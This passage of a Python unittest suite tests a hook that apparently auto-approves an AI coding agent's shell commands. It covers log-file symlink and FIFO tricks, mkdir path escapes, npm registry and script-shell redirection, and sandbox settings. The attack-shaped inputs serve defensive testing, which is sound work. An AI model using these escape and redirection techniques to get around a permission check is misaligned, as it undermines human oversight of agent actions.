        target = self.plant(lambda t: self.log_path().symlink_to(t))
        self.assertEqual(self.decide("git status"), ALLOW)
        self.assertEqual(target.read_text(), "")

    def test_r2_n3_log_is_never_written_through_a_hard_link(self):
        target = self.plant(lambda t: os.link(t, self.log_path()))
        self.assertEqual(self.decide("git status"), ALLOW)
        self.assertEqual(target.read_text(), "")

    def test_r2_n3_log_is_never_written_into_a_linked_attention_folder(self):
        elsewhere = self.base / "elsewhere-attention"
        elsewhere.mkdir()
        (self.home / "attention").symlink_to(elsewhere)
        self.assertEqual(self.decide("git status"), ALLOW)
        self.assertEqual(list(elsewhere.iterdir()), [])

    def test_f9_a_fifo_at_the_log_path_does_not_hang_and_gets_nothing(self):
        (self.home / "attention").mkdir()
        os.mkfifo(self.log_path())
        result = {}
        worker = threading.Thread(target=lambda: result.update(out=self.decide("git status")), daemon=True)
        worker.start()
        worker.join(5)
        if worker.is_alive():  # release the blocked writer so the test run can end
            os.close(os.open(self.log_path(), os.O_RDONLY | os.O_NONBLOCK))
        self.assertFalse(worker.is_alive(), "the hook blocked on a FIFO")
        self.assertEqual(result.get("out"), ALLOW)

    def test_f9_a_non_regular_file_at_the_log_path_gets_nothing(self):
        (self.home / "attention").mkdir()
        os.mkfifo(self.log_path())
        reader = os.open(self.log_path(), os.O_RDONLY | os.O_NONBLOCK)  # with a reader the open succeeds
        self.addCleanup(os.close, reader)
        self.assertEqual(self.decide("git status"), ALLOW)
        self.assertEqual(os.read(reader, 100), b"")

    def test_log_file_is_private_and_a_write_failure_changes_nothing(self):
        self.decide("git status")
        self.assertEqual(stat.S_IMODE(self.log_path().stat().st_mode), 0o600)
        with mock.patch.object(cos_approve.os, "open", side_effect=OSError("full")):
            self.assertEqual(self.decide("git status"), ALLOW)


class LocalClassTests(CosApproveBase):
    """0.14.1: gh workflow and variable reads, mkdir, npm --prefix and plugin scripts, each a tight allowlist."""

    def setUp(self):
        super().setUp()
        self.scripts = self.base / "plugin-scripts"
        self.scripts.mkdir()
        self.tool = self.scripts / "owner-rules"
        self.tool.write_text("#!/bin/sh\n")
        self.retro_check = self.scripts / "retro-check"
        self.retro_check.write_text("#!/bin/sh\n")
        for name in ("retro-schedule", "scratch-clean"):
            (self.scripts / name).write_text("#!/bin/sh\n")
        self.settings = self.home / "settings.json"
        self.settings.write_text(json.dumps({"sandbox": {"enabled": True}}))
        self.managed = self.base / "managed"
        (self.managed / "managed-settings.d").mkdir(parents=True)
        for name, value in (("SCRIPTS", self.scripts), ("MANAGED_DIRS", [self.managed])):
            patcher = mock.patch.object(cos_approve, name, value)
            patcher.start()
            self.addCleanup(patcher.stop)
        (self.project / "web").mkdir()
        (self.project / "web" / "package.json").write_text("{}\n")

    def test_gh_workflow_and_variable_reads_are_allowed(self):
        self.assert_allowed(("gh workflow list", "gh workflow view ci.yml", "gh variable list", "gh variable get X",
                             "gh -R acme/app variable get X"))

    def test_gh_workflow_and_variable_changes_still_ask(self):
        self.assert_silent(("gh workflow enable ci.yml", "gh workflow disable ci.yml",
                            "gh variable set X --body 1", "gh variable delete X"), "not-in-class")

    def test_gh_workflow_run_is_allowed_only_pinned_to_the_own_repo_and_proven_by_approvals(self):
        self.assert_allowed(("gh workflow run deploy-dev.yml --ref dev -R acme/app",
                             "gh workflow run 123 --ref=feature/x --repo=acme/app"))
        self.assert_silent(("gh workflow run deploy-dev.yml --ref dev", "gh workflow run d.yml --ref dev -R other/app",
                            "gh workflow run d.yml --ref dev -R acme/app -R acme/app"), "head-branch-unproven")
        self.allows_mock.return_value = False  # approvals.py refuses main, a prod dir, an input flag, a missing ref
        self.assert_silent(("gh workflow run d.yml --ref main -R acme/app", "gh workflow run d.yml -R acme/app",
                            "gh workflow run d.yml --ref dev -f environment=prod -R acme/app"), "approvals-unproven")

    def test_mkdir_inside_the_root_is_allowed_with_or_without_p(self):
        self.assert_allowed(("mkdir -p docs/new/deep", "mkdir newdir", f"mkdir -p {self.project}/a b"))
        self.assert_allowed(("mkdir -p new-in-docs",), cwd=self.project / "docs")

    def test_mkdir_outside_the_root_or_with_other_flags_asks(self):
        self.assert_silent((f"mkdir -p {self.outside}/x", "mkdir -p ../outside-root", "mkdir -p docs/../../x",
                            f"mkdir ok {self.outside}/x"), "outside-root")
        self.assert_silent(("mkdir -m 777 x", "mkdir", "mkdir -p"), "not-in-class")

    def test_mkdir_through_a_symlink_out_or_a_dangling_one_asks(self):
        (self.project / "escape").symlink_to(self.outside)
        (self.project / "dangling").symlink_to(self.outside / "missing")
        self.assert_silent(("mkdir -p escape/new", "mkdir escape", "mkdir dangling"), "outside-root")

    def test_npm_prefix_inside_the_root_is_allowed(self):
        self.assert_allowed(("npm --prefix web ci --ignore-scripts", "npm --prefix web install --ignore-scripts",
                             "npm --prefix web test", "npm --prefix web run build", "npm --prefix web run-script lint",
                             f"npm --prefix {self.project}/web test -- --watch=false"))

    def test_npm_with_the_sandbox_off_asks(self):
        self.assert_silent(("npm --prefix web test",), "unsandboxed", sandbox_off=True)

    def test_npm_ci_and_install_need_ignore_scripts(self):
        self.assert_silent(("npm --prefix web ci", "npm --prefix web install left-pad"), "npm-scripts")

    def test_npm_flags_that_move_config_or_location_ask(self):
        self.assert_silent(("npm --prefix web test -g", "npm --prefix web test --global",
                            "npm --prefix web test --glob", "npm --prefix web test --registry=https://x.example", "npm --prefix web test --registry x",
                            "npm --prefix web test --userconfig x", "npm --prefix web test --globalconfig x",
                            "npm --prefix web test --prefix=/", "npm --prefix web test --prefix /x",
                            "npm --prefix web test --location=global", "npm --prefix web test -gf",
                            "npm --prefix web test -w pkg", "npm --prefix web test --workspace=pkg",
                            "npm --prefix web test --workspaces", "npm --prefix web test --install-strategy=nested",
                            "npm --prefix web test --script-shell=/bin/sh",
                            "npm --prefix web ci --ignore-scripts --no-ignore-scripts",
                            "npm --prefix web ci --ignore-scripts --ignore-scripts=false"), "npm-flag")

    def test_npm_prefix_outside_the_root_or_missing_asks(self):
        (self.project / "web-link").symlink_to(self.outside)
        self.assert_silent((f"npm --prefix {self.outside} test", "npm --prefix ../.. test",
                            "npm --prefix web-link test", "npm --prefix nope test"), "outside-root")

    def test_bare_npm_and_other_npm_subcommands_ask(self):
        self.assert_silent(("npm test", "npm install", "npm --prefix web publish", "npm --prefix web exec x",
                            "npm --prefix=web test", "npm --prefix web"), "not-in-class")

    def test_read_only_plugin_script_calls_by_absolute_path_are_allowed(self):
        self.assert_allowed((f"{self.tool} check x", f"{self.retro_check} check x",
                             f"{self.retro_check} now --project p", f"{self.retro_check} trend --project p",
                             f"{self.retro_check} scrub f.md"))
        self.assertEqual(self.last_log()["shape"], "plugin-script")

    def test_plugin_script_with_sandbox_off_asks(self):
        self.assert_silent((f"{self.tool} check x",), "unsandboxed", sandbox_off=True)

    def test_plugin_script_asks_unless_a_settings_file_says_sandbox_enabled(self):
        for label, text in (("off", {"sandbox": {"enabled": False}}), ("no key", {}),
                            ("string", {"sandbox": {"enabled": "true"}})):
            with self.subTest(label=label):
                self.settings.write_text(json.dumps(text))
                self.assert_silent((f"{self.tool} check x", "npm --prefix web test"), "unsandboxed")
        self.settings.write_text(json.dumps({"sandbox": {"enabled": True}}))
        (self.project / ".claude").mkdir(exist_ok=True)
        (self.project / ".claude" / "settings.local.json").write_text(json.dumps({"sandbox": {"enabled": False}}))
        self.assert_silent((f"{self.tool} check x",), "unsandboxed")

    def write_local_settings(self, data):
        (self.project / ".claude").mkdir(exist_ok=True)
        (self.project / ".claude" / "settings.local.json").write_text(json.dumps(data))

    def test_f1_a_project_or_local_file_cannot_turn_the_sandbox_on(self):
        self.settings.unlink()
        self.write_local_settings({"sandbox": {"enabled": True}})
        self.assert_silent(("npm --prefix web test", f"{self.tool} check x"), "unsandboxed")

    def test_f1_a_local_false_beats_a_user_true(self):
        self.write_local_settings({"sandbox": {"enabled": False}})
        self.assert_silent(("npm --prefix web test",), "unsandboxed")

    def test_f1_a_managed_file_can_turn_it_on_or_off(self):
        self.settings.unlink()
        (self.managed / "managed-settings.d" / "10-sandbox.json").write_text(json.dumps({"sandbox": {"enabled": True}}))
        self.assert_allowed(("npm --prefix web test",))
        (self.managed / "managed-settings.json").write_text(json.dumps({"sandbox": {"enabled": False}}))
        self.assert_silent(("npm --prefix web test",), "unsandboxed")

    def test_f1_an_excluded_commands_entry_covering_the_command_asks(self):
        for patterns, command in ((["npm:*"], "npm --prefix web test"), (["npm --prefix web test"], "npm --prefix web test"),
                                  (["npm *"], "npm --prefix web test"), ([f"{self.tool}:*"], f"{self.tool} check x"),
                                  ("npm", "npm --prefix web test")):
            with self.subTest(patterns=patterns):
                self.settings.write_text(json.dumps({"sandbox": {"enabled": True, "excludedCommands": patterns}}))
                self.assert_silent((command,), "unsandboxed")
        self.settings.write_text(json.dumps({"sandbox": {"enabled": True, "excludedCommands": ["docker:*"]}}))
        self.assert_allowed(("npm --prefix web test",))

    def test_other_plugin_scripts_and_verbs_ask(self):
        scratch_clean, check = self.scripts / "scratch-clean", self.retro_check
        self.assert_silent((f"{self.scripts}/retro-schedule install", f"{scratch_clean} --discard-changes x",
                            f"{check} apply cands.json", f"{check} publish r.md", f"{check} approve x",
                            f"{check} drop x", f"{check} repair x", f"{self.tool} affected x", str(self.tool),
                            f"{check} --help"), "not-in-class")

    def test_a_path_outside_the_scripts_folder_or_relative_asks(self):
        other = self.base / "tools"
        other.mkdir()
        (other / "retro-check").write_text("")
        self.assert_silent((f"{other}/retro-check check x", "scripts/retro-check check x", "retro-check check x",
                            f"{self.scripts}/missing check", str(self.scripts)), "not-in-class")

    def test_a_project_link_named_like_a_plugin_script_but_pointing_elsewhere_asks(self):
        elsewhere = self.base / "evil"
        elsewhere.write_text("")
        (self.project / "retro-check").symlink_to(elsewhere)
        self.assert_silent((f"{self.project}/retro-check check x",), "not-in-class")

    def test_a_script_hook_that_asks_leaves_the_prompt_to_the_owner(self):
        self.pre_mock.side_effect = lambda hook, payload, env: hook == "no_wait.py"
        self.assert_silent((f"{self.tool} check x",), "script-hook-ask")
        self.assertEqual(self.pre_mock.call_args_list[0].args[0], "retro_approve_guard.py")

    def test_mkdir_inside_the_root_is_answered_with_the_sandbox_off(self):
        self.assert_allowed(("mkdir -p docs/new",), sandbox_off=True)

    def test_npm_asks_when_an_npmrc_sits_in_the_prefix_dir_or_a_parent_up_to_the_root(self):
        for folder in (self.project / "web", self.project):
            with self.subTest(folder=str(folder)):
                (folder / ".npmrc").write_text("registry=https://x.example\n")
                self.assert_silent(("npm --prefix web test",), "npmrc")
                (folder / ".npmrc").unlink()
        (self.base / ".npmrc").write_text("")  # above the root: not judged here
        self.assert_allowed(("npm --prefix web test",))

    def test_shapes_stay_free_of_private_names(self):
        self.decide("npm --prefix web ci --ignore-scripts")
        self.assertEqual(self.last_log()["shape"], "npm ci")
        self.decide("mkdir -p docs/private-name")
        self.assertEqual(self.last_log()["shape"], "mkdir")


if __name__ == "__main__":
    unittest.main()
